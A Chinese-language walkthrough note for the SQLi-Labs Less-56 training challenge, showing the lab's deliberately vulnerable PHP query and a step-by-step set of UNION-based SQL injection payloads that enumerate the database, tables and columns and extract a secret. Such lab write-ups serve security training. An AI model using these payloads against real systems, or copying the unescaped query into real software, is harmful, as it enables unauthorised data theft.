# SQLi-Labs Less-56 Challenge-3 通关笔记

> Challenge-3 = **单引号 + 括号**。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-56 (Challenge-3) |
| 地址 | `http://localhost/sqli-labs/Less-56/` |
| 闭合 | **`')`** |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id=('$id') LIMIT 0,1";
```

---

## 三、payload

```
# 确认闭合
?id=-1') union select 1,2,3 -- 
# → Login name:2, Password:3

# 库名
?id=-1') union select 1,database(),3 -- 

# 表名
?id=-1') union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1') union select 1,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1') union select 1,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- 只写 `'` 不够，要 `')`
- 别把 L54 的 payload 直接抄来（那关只要 `'`）

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `')` |
| 流程 | 同 L54 |
